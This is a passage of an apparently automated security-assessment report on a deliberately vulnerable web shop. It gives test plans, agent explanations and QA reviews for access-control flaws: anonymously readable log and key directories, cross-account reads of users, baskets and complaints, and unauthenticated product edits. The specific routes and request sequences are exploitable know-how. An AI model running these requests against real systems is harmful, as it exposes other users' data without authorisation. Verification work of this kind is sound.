QA interpretation from review 2. Step 2 (observed). Authenticated account-1 request to /encryptionkeys returns identical length (7955 bytes) to the anonymous request, establishing no differential access control between signed-in and anonymous roles for this route.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-048-cde1f0a4dcc642b3-unauthenticated-directory-listing-of-keys-and-access-logs-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-072"></a>
<details>
<summary>T-072: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 6
  path: /support/logs/access.log.2026-12-27
  hypothesis: Anonymous requests can fetch server log files without authentication.
```

**Test agent's explanation** (not proof)

```text
The /support/logs/:file route is served without any authentication check. Identical log file content (same 30196-byte access.log) was returned to admin-1, account-1, account-2, and to a request without any credentials, while a random neighboring path returned 404. This confirms the access-control gap: anonymous callers can read server access log files that should require privileged access.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /support/logs, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 10 (observed). Unauthenticated request to /support/logs/access.log.2026-12-27 returned 200 with full 30196-byte log content including client IPs, timestamps and requested URLs.
QA interpretation from review 1. Step 11 (observed). Negative control to a random nonexistent neighboring path returned 404, showing the server does distinguish valid resources rather than universally bypassing routing.
QA interpretation from review 1. Step 7 (observed). Admin, account-1 and account-2 identities received identical 30196-byte content to the anonymous request, confirming no role differentiation is applied on this route.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-072-56043cca772e4af3-server-log-files-are-served-without-authentication-or-role-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-062"></a>
<details>
<summary>T-062: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Users/:id
  hypothesis: A customer token can fetch another user's record by id via GET /api/Users/:id, since the route only
    checks authentication, not ownership.
```

**Test agent's explanation** (not proof)

```text
account-1 (id=2) read its own record at step 5; unauthenticated read of the same id failed with 401 at step 6; account-2 (id=3) successfully read account-1's record (id=2) at step 11, getting the identical body as step 5; account-2's own record (id=3) at step 7 differs from account-1's record, confirming cross-account read of another user's record by id with no ownership check.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (observed). account-1 reads its own record (id=2) successfully, establishing baseline content.
QA interpretation from review 1. Step 6 (observed). Unauthenticated request to same id returns 401, confirming the negative control for auth requirement.
QA interpretation from review 1. Step 11 (observed). account-2, using its own valid token, successfully reads account-1's record (id=2), returning byte-identical body to step 5.
QA interpretation from review 1. Step 7 (observed). account-2's own record (id=3) differs from account-1's record, confirming the two are distinct accounts and the cross-read in step 11 is genuinely another user's data.
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-062-a3933c9d31016b83-any-authenticated-user-can-read-any-user-record-by-id-http-2.png`, `evidence/T-062-a3933c9d31016b83-any-authenticated-user-can-read-any-user-record-by-id-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-081"></a>
<details>
<summary>T-081: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/user/authentication-details
  hypothesis: A low-privileged customer (account-1) bearer token can read /rest/user/authentication-details and
    see all accounts' emails/roles, same data a privileged account would see; this data should be restricted to
    privileged use only.
```

**Test agent's explanation** (not proof)

```text
Account-1 (low-privileged customer) receives an identical response (status 200, length 8971) to the privileged admin-1 account when requesting /rest/user/authentication-details, as does account-2. Without credentials, the request is rejected with 401, and a random sibling path returns 500, ruling out a generic open endpoint. This confirms the authentication-details route exposes privileged user data (emails, roles, last login) to any authenticated low-privileged account identically to an admin.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). account-1 (low-privileged customer) receives an identical 200/8971-byte response as admin-1, indicating no role-based restriction on the full user-list data returned.
QA interpretation from review 1. Step 4 (observed). account-2 also receives the identical 200/8971-byte response, showing the exposure applies to any authenticated user, not just one account.
QA interpretation from review 1. Step 5 (observed). Unauthenticated request returns 401, confirming the route requires only a valid JWT rather than being fully public.
QA interpretation from review 1. Step 6 (observed). A random sibling path returns 500, ruling out a generic catch-all response and supporting that the identical cross-role response is specific to this endpoint's logic.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-081-99e7ed60155223ac-authentication-details-exposed-to-any-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-076"></a>
<details>
<summary>T-076: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /api/Complaints
  hypothesis: Any authenticated user can list all complaints via GET /api/Complaints, not just their own; account-1's
    complaint should not be visible to account-2 if properly scoped, but the finding claims it is visible.
```

**Test agent's explanation** (not proof)

```text
account-1 created a complaint containing the marker (step5) and reading GET /api/Complaints as account-1 returned both its own complaint and another user's complaint id=1 (step6). The unauthenticated request was rejected with 401 (step7). account-2, a different normal account, received the identical list including account-1's marker complaint (step8), proving the endpoint is not owner-scoped and any authenticated user can list all complaints.
```

**Other observations** (not verified)

```text
Complaint UserId appears null in responses even though created by account-1, suggesting the server doesn't even consistently record ownership, but the access-control gap is proven regardless.
Own test record: created with POST /api/Complaints, declared in server.ts, a request outside this finding's file (VER-008).
Derived request: POST /api/Complaints, resolved from the source for the write the agent sends or names. Reason: server.ts:412 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 6 (observed). account-1 GET /api/Complaints returns both its own marker complaint and another user's complaint (id=1, UserId:3), showing no owner scoping.
QA interpretation from review 1. Step 8 (observed). account-2, a distinct unprivileged account, receives the identical complaint list including account-1's marker complaint, confirming any authenticated user can read others' complaints.
QA interpretation from review 1. Step 7 (observed). Unauthenticated request is rejected with 401, ruling out that the endpoint is simply unauthenticated/public rather than improperly scoped for authenticated users.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-076-any-authenticated-user-can-list-all-complaints-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-075"></a>
<details>
<summary>T-075 · location server.ts:400 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/BasketItems/:id
  hypothesis: A normal user's JWT can read another user's basket item via GET /api/BasketItems/:id, since the handler
    does not check basket ownership.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/basket/1, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/2, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

</details>
<details>
<summary>T-075 · location server.ts:538 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Products/:id
  hypothesis: Unauthenticated PUT to /api/Products/:id can modify a product created by account-1 because the isAuthorized
    guard is missing on the finale endpoint.
```

**Test agent's explanation** (not proof)

```text
PUT /api/Products/:id accepts changes from an unauthenticated caller. Account-1 created a product with the marker and could read it back. An unauthenticated request then changed the same product's name/price to second_marker, and account-1's subsequent read showed the change, proving the isAuthorized guard is missing and anonymous callers can modify any product.
```

**Other observations** (not verified)

```text
Variant tested: PUT /api/Products/:id only; other finding variants (BasketItems) are verified in other runs.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). account-1 created product 59 with marker name, establishing ownership/baseline.
QA interpretation from review 1. Step 4 (observed). Unauthenticated PUT to /api/Products/59 succeeded (200) and changed name/price to second_marker values, with no token or cookie supplied.
QA interpretation from review 1. Step 5 (observed). account-1's subsequent GET confirms the product record was actually persisted with the anonymous-supplied changes, ruling out a stateless echo response.
```

</details>
<details>
<summary>T-075: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-075-a5df845cfa46791f-missing-authorization-on-product-update-and-basket-item-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-077"></a>
<details>
<summary>T-077: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Products/:id
  hypothesis: PUT /api/Products/:id lacks auth check, allowing unauthenticated price change on another account's
    product.
```

**Test agent's explanation** (not proof)

```text
Account-1 created product 57 with marker vrf784b90265cd64fe7 and read it back showing the marker. An unauthenticated PUT /api/Products/57 request then changed the description to second_marker vrf784b9026d2989838 without any credentials, and succeeded (200). Account-1's subsequent read of the same product shows the second_marker, proving an unauthenticated caller changed another account's record via PUT /api/Products/:id, confirming the missing authorization check.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). Account-1 created product 57 with marker description via authenticated POST, establishing ownership.
QA interpretation from review 1. Step 3 (observed). Account-1's read confirms the initial marker is present on product 57.
QA interpretation from review 1. Step 5 (observed). An unauthenticated PUT (no role) to /api/Products/57 succeeded with 200 and changed the description to the second marker, matching the declared variant inputs (price, id).
QA interpretation from review 1. Step 6 (observed). Account-1's subsequent read shows the second marker, confirming the anonymous write persisted and altered the owner's record, consistent with the restriction assumed by the Verifier (signed-in required) being violated and supported by the sibling POST/DELETE guards analogy.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-077-662d1bc7a5ddf7f7-product-update-route-lacks-authentication-and-role-check-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-071"></a>
<details>
<summary>T-071: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 7
  path: /encryptionkeys/jwt.pub
  hypothesis: The key file route serves key material without requiring any authentication or privileged role.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
The specific file confirmed accessible (jwt.pub) is an RSA public key; disclosure of a public key alone carries lower impact than a private key, though the access-control gap itself is demonstrated regardless of file sensitivity.
Experiment proof held: steps 8, 9, 10, 11, 12
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 3 (observed). Unauthenticated GET /encryptionkeys/jwt.pub returns 200 with RSA public key content.
QA interpretation from review 1. Step 12 (observed). A nonexistent file name returns 404, showing the route does restrict to existing files, but not by identity.
QA interpretation from review 1. Step 11 (open). Confirms the file returned is specifically a PUBLIC key (jwt.pub), raising the question of whether disclosure of this particular file is actually sensitive or a violation of intended authorization.
QA interpretation from review 2. Step 3 (observed). Unauthenticated GET /encryptionkeys/jwt.pub returns 200 with the RSA public key content, establishing the route serves this file without authentication.
QA interpretation from review 2. Step 12 (observed). A random filename under the same prefix returns 404, serving as a negative control confirming the route distinguishes existing vs. non-existing files.

The only file confirmed served (jwt.pub) is the public half of an RSA keypair used to verify JWT signatures. Public keys are designed for open distribution; their disclosure does not constitute 'key material' compromise in the sense the finding implies (contrasted with a private key). The assumed restriction ('requires a signed-in account') is not grounded in any operator declaration or code comment indicating this directory's public key should be gated; it is simply the Verifier's default assumption, and the content itself is strong evidence against treating it as sensitive.
Follow-up question: Was a private key file (e.g. jwt.key, any *.pem/*.key under encryptionkeys/) ever found or requested via this route, or is jwt.pub the only file confirmed reachable and served?

Serving the public verification key without authentication matches normal PKI/JWT design practice (clients/resource servers routinely need the public key to verify tokens without being signed in), which directly contradicts the assumed access-control restriction rather than supporting it. No evidence was gathered to show the directory contains anything other than this intentionally-public artifact.
Follow-up question: Does the application's own code or documentation (e.g. AGENTS.md entry for encryptionkeys/) indicate any file in that directory is meant to be private/secret, or do all listed files appear to be public verification keys?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-061"></a>
<details>
<summary>T-061: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/reviews
  hypothesis: Account-1 can overwrite account-2's review message via PATCH /rest/products/reviews without ownership
    check
```

**Test agent's explanation** (not proof)

```text
Source confirms the vulnerable route PATCH /rest/products/reviews (routes/updateProductReviews.ts:18) takes body _id/message and updates via db.reviewsCollection.update with multi:true, with no author comparison against the authenticated user (security.isAuthorized() only checks a valid JWT). To run the cross-identity-contrast proof, account-2 must first create its own review so account-1 can attempt to overwrite it by _id. The only creation route, PUT /rest/products/:id/reviews (createProductReviews), was read from server.ts (step 9) but derive_request and direct http_request to that route were both refused by the controller as not valid evidence/preparation for this finding's write proof (steps 5, 6, 10). Without an evidenced route to create the account-2-owned test review, the owner-side half of the required proof (create with marker, read back, cross-account change with second_marker, owner re-read) cannot be executed within the allowed request set. This is a missing prerequisite, not a negative result: the code path itself clearly lacks an ownership check, but runtime proof per the access-control protocol could not be completed.
```

**Other observations** (not verified)

```text
routes/updateProductReviews.ts:18 shows no author/ownership comparison between req.body.id's review and the authenticated user before updating message with multi:true.
Attempts to derive or send the review-creation route PUT /rest/products/:id/reviews for use as the owner's preparation step were refused by the controller (steps 5, 6, 10), leaving no evidenced route to create an account-2-owned review for the cross-account PATCH test.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms routes/updateProductReviews.ts updates db.reviewsCollection by body._id with multi:true and no comparison of review author to the authenticated user, only security.isAuthorized() JWT check.
QA interpretation from review 1. Step 9 (observed). server.ts confirms PATCH /rest/products/reviews is registered behind security.isAuthorized() only, and the only review-creation route is PUT /rest/products/:id/reviews (createProductReviews).
QA interpretation from review 1. Step 10 (open). Attempt to derive a request to the creation route to establish the account-2-owned prerequisite review was refused by the harness as outside this finding's recorded evidence/local imports, leaving the cross-account overwrite half of the proof unexecuted.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-050"></a>
<details>
<summary>T-050: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/basket/:id
  hypothesis: GET /rest/basket/:id returns the basket regardless of whether the caller owns it, allowing account-1
    to read account-2's basket and vice versa.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both. Agent's claim: account-1 (id 2) read its own basket (step 6), account-2 (id 3) read its own basket (step 7), an unauthenticated request to basket 2 was rejected (step 8), and account-1 successfully read account-2's basket (id 3) getting the identical data account-2 sees for its own basket (step 9). This confirms the basket GET route is not bound to the caller's identity: any authenticated user can read another user's basket by id.
```

**Other observations** (not verified)

```text
Checkout and coupon routes were not independently tested due to step budget exhaustion; GET basket access alone demonstrates the IDOR per routes/basket.ts:19.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 6 (observed). Account-1 (user id 2) successfully read its own basket (id 2), establishing a baseline owned-record response with UserId:2.
QA interpretation from review 1. Step 8 (observed). An unauthenticated request to basket id 2 was rejected with 401, serving as a negative control confirming authentication is required.
QA interpretation from review 1. Step 7 (observed). Account-2 (user id 3) read its own basket (id 3), returning data with UserId:3 (body hash 6effddb5...).
QA interpretation from review 1. Step 9 (observed). Account-1 requested basket id 3 (belonging to account-2) and received byte-identical content (same body hash as step 7, containing UserId:3), demonstrating account-1 obtained account-2's basket data by id alone, confirming the cross-account read.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-068"></a>
<details>
<summary>T-068: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/basket/:id
  hypothesis: GET /rest/basket/:id lacks ownership check; account-2 can read account-1's basket by id and vice versa.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both. Agent's claim: GET /rest/basket/:id lacks ownership check. Account-1 (UserId 2) read its own basket (step 4, basket id 1, UserId 1 — note: basket ownership keyed by basket id not matching account whoami id but consistent within test). Account-2 read its own basket id 2, UserId 2 (step 5). Account-1 then requested the same basket id 2 belonging to account-2 (step 6) and received an identical response (same body_sha256 as step 5), proving account-1 can read account-2's basket contents. An unauthenticated request to the same resource was rejected with 401 (step 7), confirming the endpoint requires login but performs no ownership check beyond that.
```

**Other observations** (not verified)

```text
Step 7 confirms unauthenticated access is blocked (requires login), but no ownership predicate exists once authenticated, allowing cross-account basket disclosure.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/1, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/2, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 4 (observed). account-1 reads its own basket (id 1), returning UserId:1, establishing the baseline owner identity.
QA interpretation from review 1. Step 5 (observed). account-2 reads its own basket (id 2), returning UserId:2, content hash 553ed66e...
QA interpretation from review 1. Step 6 (observed). account-1, authenticated, reads basket id 2 and receives an identical response (same body_sha256 as step 5), proving it accessed account-2's basket without an ownership check.
QA interpretation from review 1. Step 7 (observed). Unauthenticated request to the same basket id 2 is rejected with 401, confirming authentication is enforced but ownership is not, isolating the missing-authorization defect from missing-authentication.
QA interpretation from review 2. Step 4 (observed). Account-1 reads basket id 1 (UserId:1) establishing a baseline own-record read.
QA interpretation from review 2. Step 5 (observed). Account-2 reads its own basket id 2 (UserId:2), establishing ground-truth content for that record.
QA interpretation from review 2. Step 6 (observed). Account-1 requests basket id 2 and receives a response byte-identical to account-2's own read in step 5, demonstrating cross-account access.
QA interpretation from review 2. Step 7 (observed). Unauthenticated request to basket id 2 is rejected with 401, confirming only authentication, not ownership authorization, is enforced.

Steps already satisfy the contract: step 4 is account-1 reading its own basket (id1, UserId:1); step 5 is account-2 reading its own basket (id2, UserId:2); step 6 is account-1 reading basket id2 and getting a byte-identical response (same body_sha256) to step 5, i.e. obtaining account-2's own-record content. Step 7 shows unauthenticated access is rejected (401), isolating the gap to authorization not authentication. The verdict was marked inconclusive despite this meeting the owner+existing access-proof pattern.
Follow-up question: Please resubmit the verdict as confirmed, explicitly citing step 4 (own-basket baseline), step 5 (victim's own basket), and step 6 (attacker's cross-account read matching step 5 byte-for-byte) as the paired evidence, instead of leaving the result inconclusive.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-069"></a>
<details>
<summary>T-069 · location routes/order.ts:35 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 6
  path: /rest/basket/:id/checkout
  hypothesis: account-1 can checkout account-2's basket by id, consuming it despite not owning it
```

**Test agent's explanation** (not proof)

```text
The accepted access-control plan requires a write that creates an owner's test basket record carrying the finding's marker, then a cross-account checkout of that marker-bearing record, to prove the owner-check bypass per VER-014 and the write-proof protocol. Source inspection (routes/order.ts, server.ts, data/datacreator.ts, test/api/basket.test.ts) found no POST route that creates a basket for a given user: basket creation happens only internally in datacreator.ts at seed time, and /api/Baskets POST is explicitly disabled ('not part of API', returns 500). Without an evidenced basket-creation route, there is no way to create a marker-carrying basket as account-2 to check out, and a raw checkout POST without the marker was correctly refused (step 3) since VER-014 requires the marker in every write. The pre-existing seeded baskets (account-1's basket 1, account-2's basket 2, observed in steps 1-2) cannot be used because a write naming another account's existing record by identifier is disallowed, and they carry no marker. This is a missing prerequisite (no creatable, marker-bearing basket resource), not a negative finding about the target's access control.
```

**Other observations** (not verified)

```text
Basket creation is seed-only; no application route creates a basket for a user, so the marker-based cross-account checkout proof could not be constructed within the allowed write constraints.
Raw POST /rest/basket/2/checkout without the marker was correctly refused by the controller (step 3), confirming the write-marker requirement rather than any target behavior.
Prerequisite read: GET /rest/basket/1, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/2, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 3 (observed). A raw cross-account checkout POST without the required marker was refused by the harness (VER-014), confirming the write must carry a marker to be recorded as proof.
QA interpretation from review 1. Step 6 (observed). plan_test accepted the access-control experiment and specified that the proof needs account-2's write creating a marker-bearing basket, its read, the cross-account change, and the owner's next read.
QA interpretation from review 1. Step 9 (open). Search for a POST /rest/basket creation route found none, and /api/Baskets POST is disabled (returns 500), leaving open whether the 'existing' resource access_proof (rather than a newly created marker-bearing one) could have been used instead.

The proof_contract explicitly lists 'existing' as an allowed access_proof alongside 'owner', meaning identities need no pre-created record and the operator-declared/existing resource can supply it. The agent's inconclusive rationale assumed only a freshly created, marker-bearing basket could satisfy VER-014, without first testing whether the existing seeded basket 2 (account-2's) could serve as the 'existing' resource for the write-proof (e.g., checking if the checkout endpoint accepts a marker value in the body/path without requiring the basket itself to have been created with the marker).
Follow-up question: Did the agent attempt the access-control proof using the existing seeded basket as the 'existing' resource permitted by access_proofs, supplying the marker only in the checkout request itself, before concluding no marker-bearing basket could be produced?
```

</details>
<details>
<summary>T-069 · location server.ts:641: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/basket/:id/checkout
  hypothesis: 'Checkout route lacks ownership check: account-1 can checkout account-2''s basket, consuming it despite
    not owning it.'
```

**Test agent's explanation** (not proof)

```text
No evidenced route exists to create a basket resource with the required marker (no /api/Baskets POST found in server.ts route registrations; only test file references). Without a way to create account-2's basket carrying the marker as required by the access-control proof protocol, the owner-write/read-back/cross-account-change proof chain cannot be completed within the declared plan and routes. The checkout route itself only consumes an existing basket by id and provides no field to store a marker. Budget exhausted (1 decision remaining) before a valid preparation route could be derived.
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 4 (observed). server.ts confirms POST /rest/basket/:id/checkout is protected only by isAuthorized at the /rest/basket/:id prefix, with no visible ownership check in the route registration.
QA interpretation from review 1. Step 11 (open). No POST /api/Baskets route was found via literal string search; whether basket creation is registered through a generic scaffolding mechanism elsewhere remains unresolved, leaving the prerequisite for creating a marker-bearing basket unconfirmed rather than disproven.

The agent concluded inconclusive because it could not find a POST /api/Baskets route via a handful of literal string searches (e.g. "app.post('/api/Baskets", "restful(models.Basket)", "app.use('/api/Baskets'"). Juice Shop commonly wires generic CRUD routes for Sequelize models through a shared scaffolding call rather than a literal per-model route string, so grepping only for Basket-specific literals could miss it. The search was too narrow to establish that no basket-creation path exists at runtime.
Follow-up question: Search server.ts for the generic mechanism that registers CRUD endpoints for all Sequelize models (e.g. search for 'finale', 'resource(', or the loop/list used to build REST endpoints) to confirm whether a basket-creation route is actually registered, before relying on inconclusive.

Basket records already exist by default seed data tied to each user's login. The proof contract's access_proofs include 'existing', meaning an already-existing basket could be used as the owned resource for account-2 instead of one freshly created with a marker. The plan required a marker-based create/read/change/read chain but did not explore whether an existing identity-linked resource could satisfy the access-control proof.
Follow-up question: Can the access-control proof be satisfied using account-2's existing default basket as the 'existing' resource, with account-1 attempting checkout against it, rather than requiring a newly created marker-bearing basket?
```

</details>
<details>
<summary>T-069: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-070"></a>
<details>
<summary>T-070 · location routes/coupon.ts:18 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/basket/:id/coupon/:coupon
  hypothesis: Account-1 can set coupon on account-2's basket via PUT /rest/basket/:id/coupon/:coupon without ownership
    check.
```

**Test agent's explanation** (not proof)

```text
The finding requires PUT /rest/basket/:id/coupon/:coupon against another account's basket id to demonstrate a cross-account write. No creation route for a basket was found in source (searches for /api/Baskets POST registration and BasketItems.create returned no matches), and no GET was used to establish account-1's or account-2's actual basket id. Without an established basket id owned by a known account, a write proof (even reusing coupon field as marker per QA suggestion) cannot be constructed with confidence that the id used belongs to the intended owner versus an arbitrary/nonexistent basket. The remaining decision budget (1) does not allow executing the multi-step owner-write/read/cross-account-write/re-read sequence needed to properly cite proof steps. No request was sent that demonstrates the vulnerability or its absence, so no reproducibility conclusion can be drawn.
```

**Other observations** (not verified)

```text
Searches for basket creation routes (/api/Baskets POST, BasketItems.create, restful(models.Basket)) found no matching source lines, leaving the basket-id prerequisite unresolved.
QA raised a valid alternative (coupon field itself as marker) but it still requires first establishing account-1's own basket id via an un-executed GET, which the remaining budget did not permit.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 2 (open). plan_test accepted with marker/second_marker generated, but subsequent steps never executed the write/read/change/reread sequence using the coupon field itself as marker carrier; instead the agent searched for an unrelated basket-creation route and gave up.
QA interpretation from review 1. Step 10 (observed). Searches for /api/Baskets creation routes returned no matches, which is irrelevant since the basket under test already exists per-user and the coupon field can carry the marker without needing a creation route.

Agent declared inconclusive only because no basket-creation route existed for a marker record. But the coupon field on an existing basket, via the already-permitted PUT/GET /rest/basket/:id/coupon/:coupon routes, can itself serve as the marker, avoiding the need to create a basket. The write/read/change/reread sequence was never attempted: account-1 PUT marker coupon on own basket, GET to confirm; account-2 PUT second_marker on account-1's basket id; account-1 GET again to check overwrite. The agent only searched for an unrelated creation endpoint and stopped.
Follow-up question: Using the permitted PUT/GET /rest/basket/:id/coupon/:coupon routes, can you run: account-1 PUT own basket with marker coupon, GET to confirm; account-2 PUT same basket id with second_marker coupon; account-1 GET again to check for overwrite?
```

</details>
<details>
<summary>T-070 · location server.ts:642: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/basket/:id/coupon/:coupon
  hypothesis: account-1 can set a coupon on account-2's basket by calling PUT /rest/basket/:id/coupon/:coupon with
    account-2's basket id, since applyCoupon does not check basket ownership.
```

**Test agent's explanation** (not proof)

```text
The finding requires PUT /rest/basket/:id/coupon/:coupon using another account's basket id. Baskets already exist per-user (ids 2 and 3) and there is no evidenced basket-creation route to establish a fresh owner-created test basket, so a write proof could not be constructed without naming an existing record in the path, which the write policy forbids (VER-014). The attempted write was refused for that reason. Read-only checks (steps 6,8) only confirmed each account could read its own basket; no cross-account write could be executed within policy, so the ownership-check bypass could not be exercised.
```

**Other observations** (not verified)

```text
GET /rest/basket/:id returns the basket including UserId, confirming each account's own basket is distinct (steps 6,8).
No source route for basket creation (e.g. POST /api/Baskets) was found via search, preventing the own-resource write proof pattern.
Direct write attempt to an existing basket id was refused by policy as it would name another account's possible record in the path (step 10).
